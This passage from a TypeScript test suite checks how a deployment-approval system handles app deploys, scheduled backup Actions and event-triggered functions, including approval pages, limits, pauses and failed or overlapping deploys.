    expect((await f.deployApp()).askId).toBe(asked.askId);
    await f.approve("jo", asked.askId);

    const first = (await f.deployApp()).data;
    expect(await f.opens(first)).toMatchObject({ ok: true });
    f.report(first.jobId, { kind: "start" });
    expect((await f.deployApp()).data).toMatchObject({ running: { jobId: first.jobId } });
    expect((await f.deployApp("b")).data).toEqual({ running: { since: expect.any(Number) } });
    f.report(first.jobId, { kind: "exit", code: 1, signal: null });
    expect(outcomes(f)).toEqual(["committed"]);

    const second = (await f.deployApp()).data;
    expect(second.jobId).not.toBe(first.jobId);
    expect(await f.opens(second)).toMatchObject({ ok: true });
    f.report(second.jobId, { kind: "start" });
    f.report(second.jobId, live);
    expect(outcomes(f)).toEqual(["confirmed"]);
    expect(f.requests()).toEqual(["consumed"]);
    // The approvals are used up, so the same deploy asks again.
    expect(await f.deployApp()).toMatchObject({ ok: false, identityRequest: true });
  });

  describe("with Actions that run by themselves", () => {
    const DAY = 24 * HOUR;
    const backup = {
      title: "Backup",
      level: "control",
      run: ["restic", "backup"],
      schedule: "0 3 * * *",
    };
    /** The share also reaches the machine. */
    const ready = (f: Fixture) => {
      putCard(f.sql, card("box", { roomId: "garden", capabilities: { place: {} } }));
      f.restart();
      f.changed();
      return vi.spyOn(ConnectBridge.prototype, "startJob").mockResolvedValue({ pid: 1 });
    };
    const lands = async (f: Fixture, data: { pass: string; jobId: string }) => {
      expect(await f.opens(data)).toMatchObject({ ok: true });
      f.report(data.jobId, { kind: "start" });
      f.report(data.jobId, live);
      await new Promise((resolve) => setTimeout(resolve, 20));
    };
    const send = (f: Fixture, actions: object, digest = "a") => f.deployApp(digest, {}, { actions });
    const deployed = async (f: Fixture, actions: object, digest?: string) => {
      const { askId } = await send(f, actions, digest);
      await both(f, askId);
      const done = await send(f, actions, digest);
      expect(done, JSON.stringify(done)).toMatchObject({ ok: true });
      await lands(f, done.data);
      return askId!;
    };
    const night = async (f: Fixture) => {
      f.advance(DAY);
      await f.ticks();
    };
    const approvalOf = async (f: Fixture, name = "backup") => {
      const { data } = await f.op("owner", "actions.schedules", { cardId: "app" });
      return data.schedules.find((each: { actionName: string }) => each.actionName === name)?.approval;
    };

    describe("second look at #1007", () => {
      const clean = { ...backup, title: "Clean", run: ["prune"] };
      const onCard = (f: Fixture) =>
        loadGraph(f.sql).cards.get("app" as never)!.capabilities["actions"]?.config;
      const set = (f: Fixture, actions: object) =>
        f.op("owner", "actions.configure", { cardId: "app", actions });
      scenario("the next try leaves what the owner changed since the first", async (f) => {
        ready(f);
        await set(f, { backup, clean });
        const next = { backup, clean: { ...clean, run: ["prune", "all"] } };
        await both(f, (await send(f, next)).askId);
        const { data } = await send(f, next);
        expect(await f.opens(data)).toMatchObject({ ok: true });
        f.report(data.jobId, { kind: "start" });
        f.report(data.jobId, { kind: "exit", code: 1, signal: null });
        await set(f, { clean: { ...clean, run: ["safe"] } });
        const again = await send(f, next);
        if (!again.ok) return;
        await lands(f, again.data);
        expect(onCard(f)).not.toHaveProperty("backup");
        expect(onCard(f)).toMatchObject({ clean: { run: ["safe"], grantedBy: "owner" } });
      });
      scenario("a deploy that an older kitshn started still changes the Actions", async (f) => {
        ready(f);
        f.flags.enabled = false;
        f.unshare();
        f.grant("garden", "bot", { id: "outright" });
        f.changed();
        await lands(f, (await send(f, { backup })).data);
        const { data } = await send(f, { backup: { ...backup, run: ["new"] } }, "b");
        f.sql.exec("UPDATE deploy_starts SET upload=json_remove(upload,'$.before')");
        await lands(f, data);
        expect(onCard(f)).toMatchObject({ backup: { run: ["new"] } });
      });
    });

    describe("and functions that events start", () => {
      const A = "a".repeat(40);
      const B = "b".repeat(40);
      const fn = (name: string, revision = A, more: object = {}) => ({
        on: "site.submitted",
        where: { subject: "form" },
        runOn: "studio",
        handler: { kind: "recipe", repo: "app", export: name, revision },
        recipe: { source: "acme/shop", name },
        ...more,
      });
      const prepared = (f: Fixture) => {
        ready(f);
        machineOf(f);
        vi.spyOn(ConnectBridge.prototype, "takesRuns").mockReturnValue(true);
        const site = { workload: { driver: "site" } };
        putCard(f.sql, card("form", { roomId: "garden", capabilities: site as never }));
        const repo = { owner: "acme", name: "shop", slug: "shop", repoId: "777", defaultBranch: "main" };
        const workload = { driver: "compose", hostname: "app.example.com" };
        const app = { roomId: "garden", placeId: "box", capabilities: { workload, repo } };
        putCard(f.sql, card("app", app as never));
        f.restart();
        f.changed();
      };
      const send = (f: Fixture, specs: readonly object[], actions: object = {}, digest = "a") =>
        f.deployApp(digest, {}, { actions, subscriptions: { source: "acme/shop", specs } });
      const deployed = async (f: Fixture, specs: readonly object[], actions: object = {}, digest = "a") => {
        const asked = await send(f, specs, actions, digest);
        expect(asked, JSON.stringify(asked)).toMatchObject(asks);
        await both(f, asked.askId);
        const done = await send(f, specs, actions, digest);
        expect(done, JSON.stringify(done)).toMatchObject({ ok: true });
        return { request: asked.askId!, data: done.data };
      };
      const all = async (f: Fixture) => (await f.op("bot", "subscriptions.list", {})).data.subscriptions;
      const seen = async (f: Fixture) =>
        Object.fromEntries(
          (await all(f)).map(({ spec, approval }: any) => [
            spec.recipe.name,
            [spec.handler.revision?.slice(0, 1), approval?.request, approval?.ended?.why ?? null],
          ]),
        );
      /** What `kitshn deploy` does afterwards. */
      const compares = async (f: Fixture, specs: readonly object[]) =>
        f.op("bot", "subscriptions.replace", {
          source: "acme/shop",
          expected: (await all(f)).map(({ id, version }: any) => ({ id, version })),
          keep: [],
          specs,
        });

      scenario("one request covers the app, its Actions and its functions", async (f) => {
        prepared(f);
        const specs = [fn("welcome"), fn("tidy", A, { on: "place.wake", where: { subject: "box" } })];
        const { request, data } = await deployed(f, specs, { backup });
        const { lines } = (await f.view("jo", request))!.decision!;
        const texts = lines.map(({ text }) => text);
        expect(texts).toContain(
          "Function welcome · Runs when somebody adds a row to form, as bot, however often that is.",
        );
        for (const name of ["welcome", "tidy"])
          expect(texts.join()).toContain(`Function ${name} · Runs directly on box, not in a container.`);
        expect(texts).toContain("Function welcome · Comes from the recipe of app, commit aaaaaaa.");
        expect(texts.join()).toContain("Action backup · Runs by itself");
        expect(texts).toContain(
          "All 3 can do everything on box, and bot could copy its key. That works until an owner connects box again.",
        );
        // Nothing changes before the app is live.
        expect(await all(f)).toEqual([]);
        await lands(f, data);
        expect(await seen(f)).toEqual({ welcome: ["a", request, null], tidy: ["a", request, null] });
        expect(await approvalOf(f)).toMatchObject({ request, ended: null });
        expect(await compares(f, specs)).toMatchObject({ ok: true, data: { changed: 0 } });
        expect(f.requests()).toEqual(["consumed"]);
        f.hears({ id: "w1", type: "place.wake", subject: "box", data: { placeId: "box" } });
        const claimed = await f.as({ verifier: "place", externalId: "box" }, "deliveries.claim", {
          pinnedRecipes: true,
        });
        expect(claimed.data.delivery).toMatchObject({ handler: { revision: A } });
      });

      scenario(
        "a deploy that edits a build starts it again when the app is live, and else leaves it alone",
        async (f) => {
          prepared(f);
          const build = (run: string) => ({
            on: "github.tagged",
            where: { subject: "app" },
            runOn: "studio",
            handler: { kind: "command", run },
            recipe: { source: "acme/shop", name: "release" },
          });
          const claims = async () =>
            (
              await f.as({ verifier: "place", externalId: "box" }, "deliveries.claim", {
                pinnedRecipes: true,
              })
            ).data.delivery;
          const beats = async ({ deliveryId, attempt }: { deliveryId: string; attempt: number }) =>
            (
              await f.as({ verifier: "place", externalId: "box" }, "deliveries.heartbeat", {
                deliveryId,
                attempt,
              })
            ).data.status;
          const first = await deployed(f, [build("make one")]);
          await lands(f, first.data);
          const data = { repo: "acme/shop", repoId: "777", tag: "v1", sha: "a".repeat(40) };
          f.hears({ id: "t1", type: "github.tagged", subject: "app", data });
          const run = await claims();
          const same = await send(f, [build("make one")], {}, "b");
          const second = same.askId ? await deployed(f, [build("make one")], {}, "b") : same;
          await lands(f, second.data);
          expect(await beats(run)).toBe("ok");
          f.awake.add("box");
          const third = await deployed(f, [build("make two")], {}, "c");
          // The app is not live yet.
          expect(await beats(run)).toBe("ok");
          await lands(f, third.data);
          expect(await beats(run)).toBe("canceled");
          expect(await claims()).toMatchObject({ attempt: 1, handler: { run: "make two" }, event: { data } });
        },
      );

      scenario("each of a deploy ends for itself, and what stays goes on running", async (f) => {
        prepared(f);
        putRoom(f.sql, { id: "attic", name: "Attic", parentRoomId: null });
        putCard(f.sql, card("vault", { roomId: "attic" }));
        await f.op("owner", "values.set", { cardId: "vault", key: "K", value: "v", preview: false });
        f.shareAll([{ id: "keys", targetKind: "room", targetId: "attic", requirements: TWO }]);
        f.grant("attic", "jo");
        f.changed();
        const specs = [
          fn("welcome", A, { on: "place.wake", where: { subject: "box" } }),
          fn("tidy", A, { on: "place.wake", where: { subject: "box" }, secrets: ["vault"] }),
        ];
        const { request, data } = await deployed(f, specs, { backup });
        const said = (await f.view("jo", request))!.decision!.lines.map(({ text }) => text);
        expect(said).toContain(
          "Each of them ends for itself, and the others go on. Only a Pause ends them all.",
        );
        await lands(f, data);
        f.sql.exec("DELETE FROM wires WHERE id='keys'");
        // A run that goes on for one of them does not stop because of the other one.
        const on = (part: string | undefined) => f.sessionHolds({ request, part }, Date.now());
        expect([on("backup"), on(undefined)]).toEqual([true, false]);
        // Before kitshn wrote anything down.
        f.hears({ id: "w1", type: "place.wake", subject: "box", data: { placeId: "box" } });
        const claim = () =>
          f.as({ verifier: "place", externalId: "box" }, "deliveries.claim", { pinnedRecipes: true });
        const { delivery } = (await claim()).data;
        expect(delivery).toMatchObject({ handler: { export: "welcome" } });
        const lease = { deliveryId: delivery.id, attempt: delivery.attempt };
        expect(
          (await f.as({ verifier: "place", externalId: "box" }, "deliveries.credentials", lease)).error
            ?.message ?? "",
        ).not.toContain("approvals");
        expect((await claim()).data.delivery).toBeNull();
        f.changed();
        expect(await seen(f)).toEqual({ welcome: ["a", request, null], tidy: ["a", request, "share"] });
        expect(await approvalOf(f)).toMatchObject({ request, ended: null });
        // It never comes back by itself.
        f.shareAll([{ id: "keys", targetKind: "room", targetId: "attic", requirements: TWO }]);
        f.changed();
        expect((await seen(f))["tidy"]).toEqual(["a", request, "share"]);
        f.unshare();
        f.changed();
        expect((await seen(f))["welcome"]).toEqual(["a", request, "share"]);
        expect(await approvalOf(f)).toMatchObject({ request, ended: { why: "share" } });
      });

      scenario("the page names only the machines where a function can run", async (f) => {
        prepared(f);
        putMember(f.sql, {
          kind: "set",
          id: "builders",
          source: "manual",
          body: { name: "Builders" },
        } as never);
        const key = { kind: "public", publicKey: "x", fingerprint: "y" };
        const place = { machine: { clientId: "den.access", key } } as JsonObject;
        putCard(f.sql, card("den", { roomId: "shed", capabilities: { place } }));
        putMember(f.sql, { kind: "leaf", id: "den", verifier: "place", externalId: "den", body: {} });
        for (const machine of ["studio", "den"]) addMemberEdge(f.sql, "builders", machine);
        f.grant("shed", "bot", { id: "bot-shed" });
        f.changed();
        const asked = await send(f, [fn("welcome", A, { runOn: "builders" })]);
        const said = (await f.view("jo", asked.askId!))!.decision!.lines.map(({ text }) => text).join("\n");
        expect(said).toContain("Function welcome · Runs directly on den, not in a container.");
        expect(said).not.toContain("box or den");
        expect(said).not.toContain("den or box");
      });

      scenario("End on an Action after the last approval makes the deploy ask again", async (f) => {
        prepared(f);
        const first = await deployed(f, [], { backup });
        await lands(f, first.data);
        const next = { backup: { ...backup, run: ["new"] } };
        const asked = await send(f, [], next, "b");
        await both(f, asked.askId);
        const end = { cardId: "app", request: first.request, action: "backup" };
        expect(await f.op("jo", "card.look_end", end)).toMatchObject({ ok: true });
        const again = await send(f, [], next, "b");
        expect(again).toMatchObject(asks);
        expect(again.askId).not.toBe(asked.askId);
        const said = (await f.view("jo", again.askId!))!.decision!.lines.map(({ text }) => text);
        expect(said).toContain("The approvals of the Action backup ended, and it starts again.");
      });

      scenario('a machine that joined a label is no part of "only its code is new"', async (f) => {
        prepared(f);
        putMember(f.sql, {
          kind: "set",
          id: "builders",
          source: "manual",
          body: { name: "Builders" },
        } as never);
        addMemberEdge(f.sql, "builders", "studio");
        f.changed();
        const group = { runOn: "builders" };
        await lands(f, (await deployed(f, [fn("welcome", A, group)])).data);
        const first = async (revision: string, digest: string) => {
          const asked = await send(f, [fn("welcome", revision, group)], {}, digest);
          return (await f.view("jo", asked.askId!))!
            .decision!.lines.map(({ text }) => text)
            .find((text) => /code is new|its code/.test(text));
        };
        expect(await first(B, "b")).toBe("Function welcome · Only its code is new.");
        const key = { kind: "public", publicKey: "x", fingerprint: "y" };
        const place = { machine: { clientId: "den.access", key } } as JsonObject;
        putCard(f.sql, card("den", { roomId: "shed", capabilities: { place } }));
        putMember(f.sql, { kind: "leaf", id: "den", verifier: "place", externalId: "den", body: {} });
        addMemberEdge(f.sql, "builders", "den");
        f.grant("shed", "bot", { id: "bot-shed" });
        f.changed();
        expect(await first(B, "c")).toBe("Function welcome · Changes where it can run and its code.");
      });

      scenario("a deploy that asks for no function does not stop at the limit of them", async (f) => {
        prepared(f);
        f.grant("garden", "bot", { id: "outright" });
        f.changed();
        const ids = Array.from({ length: 101 }, (_, index) => `many-${index}`);
        const real = f.events().allSubscriptions();
        const spec = { on: "place.wake", where: { subject: "box" }, handler: { kind: "command", run: "x" } };
        vi.spyOn(Object.getPrototypeOf(f.events()), "allSubscriptions").mockReturnValue([
          ...real,
          ...ids.map((id) => ({ id, owner: "bot", version: 1, createdAt: 0, spec })),
        ]);
        expect(await send(f, [fn("welcome")])).toMatchObject({ ok: true });
        f.sql.exec("DELETE FROM wires WHERE id='outright'");
        f.changed();
        const { askId, error } = await send(f, [fn("welcome")], {}, "b");
        expect(askId).toBeUndefined();
        expect(error!.message).toContain("holds at most");
      });

      scenario("a deploy that fails leaves the functions of the last one", async (f) => {
        prepared(f);
        const first = await deployed(f, [fn("welcome")]);
        await lands(f, first.data);
        const { data } = await deployed(f, [fn("welcome", B)], {}, "b");
        expect(await f.opens(data)).toMatchObject({ ok: true });
        f.report(data.jobId, { kind: "start" });
        f.report(data.jobId, { kind: "exit", code: 1, signal: null });
        expect(await seen(f)).toEqual({ welcome: ["a", first.request, null] });
        // The next try needs no new approval, and brings them.
        const again = await send(f, [fn("welcome", B)], {}, "b");
        expect(again, JSON.stringify(again)).toMatchObject({ ok: true });
        await lands(f, again.data);
        expect((await seen(f))["welcome"][0]).toBe("b");
        expect(await all(f)).toHaveLength(1);
      });

      scenario("a Pause before the app is live ends them, and End holds for the next commit", async (f) => {
        prepared(f);
        const { request, data } = await deployed(f, [fn("welcome"), fn("tidy")]);
        await lands(f, data);
        const { id } = (await all(f)).find(({ spec }: any) => spec.recipe.name === "welcome");
        await f.op("jo", "subscriptions.end", { subscriptionId: id });
        const next = await deployed(f, [fn("welcome", B), fn("tidy", B)], {}, "b");
        expect(JSON.stringify((await f.view("jo", next.request))!.decision)).not.toContain("welcome");
        await lands(f, next.data);
        // The deploy brought only the other one. The comparison notes the commit, asks nobody and starts nothing.
        const after = await compares(f, [fn("welcome", B), fn("tidy", B)]);
        expect(after).toMatchObject({ ok: true, data: { changed: 1, stopped: ["welcome"] } });
        expect(await seen(f)).toEqual({ welcome: ["b", request, "end"], tidy: ["b", next.request, null] });
        const last = await deployed(f, [fn("welcome", B), fn("tidy", A)], {}, "c");
        await f.op("owner", "pause.set", { paused: true });
        await f.op("owner", "pause.set", { paused: false });
        await lands(f, last.data);
        expect((await seen(f))["tidy"]).toEqual(["a", last.request, "pause"]);
      });

      scenario("what somebody changed since the start stays, and the comparison asks", async (f) => {
        prepared(f);
        const first = await deployed(f, [fn("welcome")]);
        await lands(f, first.data);
        const { data } = await deployed(f, [fn("welcome", B)], {}, "b");
        const [{ id }] = await all(f);
        await f.op("bot", "subscriptions.delete", { subscriptionId: id });
        await lands(f, data);
        expect(await all(f)).toEqual([]);
        expect(await compares(f, [fn("welcome", B)])).toMatchObject(asks);
      });

      scenario("a function that nobody can approve stays out, and the comparison says why", async (f) => {
        prepared(f);
        const far = fn("tidy", A, { secrets: ["vault"] });
        putCard(f.sql, card("vault", { roomId: "shed" }));
        await f.op("owner", "values.set", { cardId: "vault", key: "K", value: "v", preview: false });
        f.changed();
        const LEFT = 'Not part of this: "tidy", because nobody who approves this can give what it needs.';
        const asked = await send(f, [fn("welcome"), far]);
        const { lines, things } = (await f.view("jo", asked.askId!))!.decision!;
        expect(lines).toContainEqual({ kind: "decides", text: LEFT });
        expect(things!.map(({ name }) => name)).not.toContain("tidy");
        await lands(f, (await deployed(f, [fn("welcome"), far])).data);
        expect(Object.keys(await seen(f))).toEqual(["welcome"]);
        const after = await compares(f, [fn("welcome"), far]);
        expect(after.ok).toBe(false);
        expect(after.askId).toBeUndefined();
        expect(after.error!.message).toMatch(/^"tidy": Refused: The subscriber lacks /);
        // Alone it holds nothing up either, and promises nothing that runs by itself.
        const alone = await send(f, [far], {}, "b");
        const said = (await f.view("jo", alone.askId!))!.decision!.lines.map(({ text }) => text);
        expect(said).toContain(LEFT);
        expect(said.join()).not.toContain("What runs by itself works on your approvals");
      });

      scenario("an ordinary deploy leaves them to the comparison", async (f) => {
        prepared(f);
        f.unshare();
        f.grant("garden", "bot", { id: "outright" });
        f.changed();
        const { data } = await send(f, [fn("welcome")]);
        await lands(f, data);
        expect(await all(f)).toEqual([]);
        expect(await compares(f, [fn("welcome")])).toMatchObject({ ok: true, data: { changed: 1 } });
        expect(f.requests()).toEqual([]);
      });

      scenario("each function rests only on its own needs, and so does an Action", async (f) => {
        prepared(f);
        putCard(f.sql, card("vault", { roomId: "garden" }));
        await f.op("owner", "values.set", { cardId: "vault", key: "K", value: "v", preview: false });
        f.changed();
        const { request, data } = await deployed(f, [fn("welcome"), fn("keys", A, { secrets: ["vault"] })], {
          backup,
        });
        await lands(f, data);
        const needs = (name: string) => [...approvedFor(f.sql, request, name).needs].join();
        const idOf = (name: string) =>
          "event:" +
          f
            .events()
            .allSubscriptions()
            .find(({ spec }) => spec.recipe!.name === name)!.id;
        expect(needs(idOf("keys"))).toContain('"targetId":"vault"');
        expect(needs(idOf("welcome"))).toContain('"targetId":"form"');
        for (const other of ['"targetId":"vault"', "actions.configure", "deploy.start"])
          expect(needs(idOf("welcome"))).not.toContain(other);
        expect(needs("backup")).toContain("actions.configure");
        expect(needs("backup")).not.toContain("events.run");
      });

      scenario("the page of the next deploy says what is new about its functions", async (f) => {
        prepared(f);
        const first = await deployed(f, [fn("welcome"), fn("tidy")]);
        await lands(f, first.data);
        const news = async (specs: readonly object[], digest: string) =>
          marksOf((await f.view("jo", (await send(f, specs, {}, digest)).askId!))!);
        expect(await news([fn("welcome", B), fn("tidy", B)], "b")).toEqual(["All have new code: bbbbbbb"]);
        const wake = { on: "place.wake", where: { subject: "box" } };
        expect(await news([fn("welcome", B), fn("tidy", B, wake), fn("extra", B)], "c")).toEqual([
          "All have new code: bbbbbbb",
          "tidy: changed: when it starts and what it can reach",
          "extra: new",
        ]);
      });

      scenario(
        "a function that needs nobody is not on the page, and the page claims nothing about it",
        async (f) => {
          prepared(f);
          putCard(f.sql, card("attic", { roomId: "shed", capabilities: { place: {} } }));
          putCard(f.sql, card("mail", { roomId: "shed" }));
          for (const id of ["attic", "mail"]) f.grant(id, "bot", { targetKind: "card" });
          f.changed();
          const own = (run: string) => ({
            ...fn("own", A, { on: "job.ended", where: { subject: "mail" }, runOn: "attic" }),
            handler: { kind: "command", run },
          });
          const { data } = await deployed(f, [fn("welcome"), fn("tidy"), own("one")]);
          await lands(f, data);
          await compares(f, [fn("welcome"), fn("tidy"), own("one")]);
          const next = await send(f, [fn("welcome", B), fn("tidy", B), own("two")], {}, "b");
          const seen = (await f.view("jo", next.askId!))!;
          const texts = seen.decision!.lines.map(({ text }) => text);
          expect(marksOf(seen)).toEqual(["All have new code: bbbbbbb"]);
          expect(texts.join()).not.toMatch(/\bown ·|"own"|nothing else|Its 2 functions/);
        },
      );

      scenario("a deploy leaves the open request of another app of the recipe alone", async (f) => {
        prepared(f);
        const web = await compares(f, [fn("web")]);
        expect(web).toMatchObject(asks);
        const { data } = await deployed(f, [fn("welcome")]);
        await lands(f, data);
        // `web` was never live, so the command line cannot name it as one that it keeps.
        expect(await compares(f, [fn("welcome")])).toMatchObject({ ok: true, data: { changed: 0 } });
        expect((await f.view("jo", web.askId!))!.state).toBe("pending");
      });

      describe("what happens around the deploy", () => {
        const wake = (name: string, revision = A, more: object = {}) =>
          fn(name, revision, { on: "place.wake", where: { subject: "box" }, ...more });
        const fails = async (f: Fixture, data: { pass: string; jobId: string }) => {
          expect(await f.opens(data)).toMatchObject({ ok: true });
          f.report(data.jobId, { kind: "start" });
          f.report(data.jobId, { kind: "exit", code: 1, signal: null });
        };
        const idOf = async (f: Fixture, name: string) =>
          (await all(f)).find(({ spec }: any) => spec.recipe.name === name)?.id;

        scenario("a function with a long name can end, change and go", async (f) => {
          prepared(f);
          const name = "notify_customers_about_orders";
          const { data } = await deployed(f, [fn(name)]);
          await lands(f, data);
          const id = await idOf(f, name);
          const same = await compares(f, [fn(name)]);
          const end = await f.op("jo", "subscriptions.end", { subscriptionId: id });
          const del = await f.op("bot", "subscriptions.delete", { subscriptionId: id });
          expect([same.ok, end.ok, del.ok]).toEqual([true, true, true]);
        });
        scenario("what somebody ends while the deploy runs stays ended", async (f) => {
          prepared(f);
          const first = await deployed(f, [fn("welcome")]);
          await lands(f, first.data);
          const { data } = await deployed(f, [fn("welcome", B)], {}, "b");
          expect(
            await f.op("jo", "subscriptions.end", { subscriptionId: await idOf(f, "welcome") }),
          ).toMatchObject({ ok: true });
          await lands(f, data);
          const now = await seen(f);
          expect(now["welcome"][2]).toBe("end");
        });
        scenario("the next try brings nothing that the page did not name", async (f) => {
          prepared(f);
          const first = await deployed(f, [fn("welcome"), fn("tidy")]);
          await lands(f, first.data);
          await f.op("jo", "subscriptions.end", { subscriptionId: await idOf(f, "welcome") });
          const specs = [fn("welcome", B), fn("tidy", B)];
          const next = await deployed(f, specs, {}, "b");
          expect(JSON.stringify((await f.view("jo", next.request))!.decision)).not.toContain("welcome");
          await fails(f, next.data);
          expect(
            await f.op("bot", "subscriptions.delete", { subscriptionId: await idOf(f, "welcome") }),
          ).toMatchObject({ ok: true });
          const again = await send(f, specs, {}, "b");
          if (again.ok) await lands(f, again.data);
          const now = await seen(f);
          expect(now["welcome"]).toBeUndefined();
        });
        scenario("the same without a second try: deleted between approval and start", async (f) => {
          prepared(f);
          const first = await deployed(f, [fn("welcome"), fn("tidy")]);
          await lands(f, first.data);
          await f.op("jo", "subscriptions.end", { subscriptionId: await idOf(f, "welcome") });
          const specs = [fn("welcome", B), fn("tidy", B)];
          const asked = await send(f, specs, {}, "b");
          await both(f, asked.askId);
          await f.op("bot", "subscriptions.delete", { subscriptionId: await idOf(f, "welcome") });
          const again = await send(f, specs, {}, "b");
          expect(again.ok).toBe(false);
        });
        scenario("what somebody deleted between two tries stays away", async (f) => {
          prepared(f);
          const first = await deployed(f, [fn("welcome")]);
          await lands(f, first.data);
          const next = await deployed(f, [fn("welcome", B)], {}, "b");
          await fails(f, next.data);
          const gone = await f.op("owner", "subscriptions.delete", {
            subscriptionId: await idOf(f, "welcome"),
          });
          expect(gone, JSON.stringify(gone)).toMatchObject({ ok: true });
          const again = await send(f, [fn("welcome", B)], {}, "b");
          expect(again.ok).toBe(true);
          await lands(f, again.data);
          expect(await all(f)).toEqual([]);
        });
        scenario("the limit of 100 holds", async (f) => {
          prepared(f);
          const many = (from: number, count: number) =>
            Array.from({ length: count }, (_, i) => fn("f" + (from + i)));
          for (let i = 0; i < 98; i++)
            f.events().putSubscription(
              "other" + i,
              "bot" as never,
              { ...fn("o" + i), recipe: { source: "acme/other", name: "o" + i } } as never,
              Date.now(),
              Date.now(),
            );
          const asked = await send(f, many(0, 5));
          expect(asked.askId).toBeUndefined();
          expect(asked.error!.message).toContain("at most 100 subscriptions");
          expect(f.requests()).toEqual([]);
          expect(await send(f, many(0, 2))).toMatchObject(asks);
        });
        scenario("a hundred long commands", async (f) => {
          prepared(f);
          const big = Array.from({ length: 100 }, (_, i) =>
            wake("f" + i, A, { handler: { kind: "command", run: `echo ${i} ` + "x".repeat(4000) } }),
          );
          const { data } = await deployed(f, big);
          await lands(f, data);
          expect(await all(f)).toHaveLength(100);
          expect(await compares(f, big)).toMatchObject({ ok: true, data: { changed: 0 } });
        });
        for (const [what, change] of Object.entries({
          "the share of the caller goes": (f: Fixture) => f.unshare(),
          "the caller gets the same share anew": async (f: Fixture) => {
            f.unshare();
            f.changed();
            f.share(TWO);
          },
          "one who approved loses the Room": (f: Fixture) =>
            putWire(f.sql, {
              id: "jo",
              targetKind: "room",
              targetId: "shed",
              who: "jo",
              level: "control",
              ops: null,
              endsAt: null,
              asks: null,
              needsPasskey: false,
            } as never),
        }))
          scenario("before the app is live: " + what, async (f) => {
            prepared(f);
            const { data } = await deployed(f, [wake("tidy")]);
            expect(await f.opens(data)).toMatchObject({ ok: true });
            f.report(data.jobId, { kind: "start" });
            await change(f);
            f.changed();
            f.report(data.jobId, live);
            await new Promise((resolve) => setTimeout(resolve, 20));
            const rows = f.events().allSubscriptions();
            const { approvalStands } = await import("../src/v3/kernel/standing.ts");
            const stands = rows.map((sub) => approvalStands(f.sql, sub.request, "event:" + sub.id));
            f.hears({ id: "w1", type: "place.wake", subject: "box", data: { placeId: "box" } });
            const claimed = await f.as({ verifier: "place", externalId: "box" }, "deliveries.claim", {
              pinnedRecipes: true,
            });
            expect(claimed.data?.delivery ?? null).toBeNull();
            expect(stands.every((each) => !each)).toBe(true);
          });
        scenario("storing fails after the app is live, and the comparison repairs it", async (f) => {
          prepared(f);
          const { data } = await deployed(f, [fn("welcome"), fn("tidy")], { backup });
          const put = vi
            .spyOn(Object.getPrototypeOf(f.events()), "putSubscription")
            .mockImplementationOnce(() => {
              throw new Error("full");
            });
          await lands(f, data);
          put.mockRestore();
          expect(await all(f)).toEqual([]);
          expect(await approvalOf(f)).toMatchObject({ ended: null });
          const after = await compares(f, [fn("welcome"), fn("tidy")]);
          expect(after).toMatchObject(asks);
          await both(f, after.askId);
          expect(await compares(f, [fn("welcome"), fn("tidy")])).toMatchObject({
            ok: true,
            data: { changed: 2 },
          });
        });
        scenario("kitshn restarts while the machine works", async (f) => {
          prepared(f);
          const { data, request } = await deployed(f, [fn("welcome")]);
          expect(await f.opens(data)).toMatchObject({ ok: true });
          f.report(data.jobId, { kind: "start" });
          f.restart();
          f.changed();
          f.report(data.jobId, live);
          await new Promise((resolve) => setTimeout(resolve, 20));
          expect(await seen(f)).toEqual({ welcome: ["a", request, null] });
        });
        scenario("of two deploys only the newer one lands", async (f) => {
          prepared(f);
          const first = await deployed(f, [fn("welcome")]);
          const second = await deployed(f, [fn("welcome", B)], {}, "b");
          await lands(f, second.data);
          f.report(first.data.jobId, live);
          await new Promise((resolve) => setTimeout(resolve, 20));
          expect(await seen(f)).toEqual({ welcome: ["b", second.request, null] });
        });
        scenario("a function that moves, and another recipe with the same name", async (f) => {
          prepared(f);
          const other = { ...fn("welcome"), recipe: { source: "acme/other", name: "welcome" } };
          f.events().putSubscription("other", "bot" as never, other as never, Date.now(), Date.now());
          const old = fn("welcome", A, {
            handler: { kind: "recipe", repo: "form", export: "old", revision: A },
          });
          f.events().putSubscription("moved", "bot" as never, old as never, Date.now(), Date.now());
          f.events().putSubscription("left", "bot" as never, fn("left") as never, Date.now(), Date.now());
          const { data } = await deployed(f, [fn("welcome")]);
          await lands(f, data);
          const now = (await all(f))
            .map(({ id, spec }: any) => [id, spec.recipe.source, spec.handler.repo])
            .sort();
          expect(now).toEqual([
            ["left", "acme/shop", "app"],
            ["moved", "acme/shop", "app"],
            ["other", "acme/other", "app"],
          ]);
          // The comparison removes what left the recipe, and asks nobody.
          expect(await compares(f, [fn("welcome")])).toMatchObject({ error: { code: "invalid" } });
        });

        scenario("every command line reads the list of a function with a long name", async (f) => {
          prepared(f);
          const { data } = await deployed(f, [fn("notify_customers_about_orders")]);
          await lands(f, data);
          const { eventOps } = await import("@kitshn/core");
          const { Schema } = await import("effect");
          const list = (await f.op("owner", "subscriptions.list", {})).data;
          const read = Schema.decodeUnknownOption(eventOps["subscriptions.list"].output as never)(list);
          expect((read as any)._tag).toBe("Some");
        });
        scenario("a deploy that cannot work asks nobody, also with functions", async (f) => {
          prepared(f);
          const bad = { envNames: ["1 BAD"] };
          const withThem = await f.deployApp("a", bad, {
            actions: {},
            subscriptions: { source: "acme/shop", specs: [fn("welcome")] },
          });
          const unguarded = await f.deployApp(
            "a",
            { files: undefined },
            { subscriptions: { source: "acme/shop", specs: [fn("welcome")] } },
          );
          expect([withThem.askId, unguarded.askId]).toEqual([undefined, undefined]);
        });
        scenario("a repository gets what several people can give, and one person the rest", async (f) => {
          prepared(f);
          f.share(TWO, { who: "shop" });
          putCard(f.sql, card("vault", { roomId: "shed" }));
          await f.op("owner", "values.set", { cardId: "vault", key: "K", value: "v", preview: false });
          f.changed();
          const specs = [fn("welcome"), fn("far", A, { secrets: ["vault"] })];
          const input = {
            cardId: "app",
            key: f.thumbprint,
            hostnames: ["app.example.com"],
            bundle: {
              file: "compose.yaml",
              port: null,
              environment: "production",
              recipeKey: "app",
              dump: null,
              files: { count: 1, digest: "a".repeat(64) },
              envNames: ["TOKEN"],
            },
            actions: {},
            subscriptions: { source: "acme/shop", specs },
          };
          const start = () => f.run("1", undefined, { name: "deploy.start", input });
          const asked = await start();
          expect(asked).toMatchObject(asks);
          const text = JSON.stringify((await f.view("jo", asked.askId!))!.decision);
          // One person can give this one, but not with this request.
          expect(text).toContain('Not part of this: \\"far\\"');
          expect(text.split("far")).toHaveLength(2);
          expect(text).not.toContain("vault");
          await both(f, asked.askId);
          await lands(f, (await start()).data);
          const subs = f.events().allSubscriptions();
          const after = await f.run("1", undefined, {
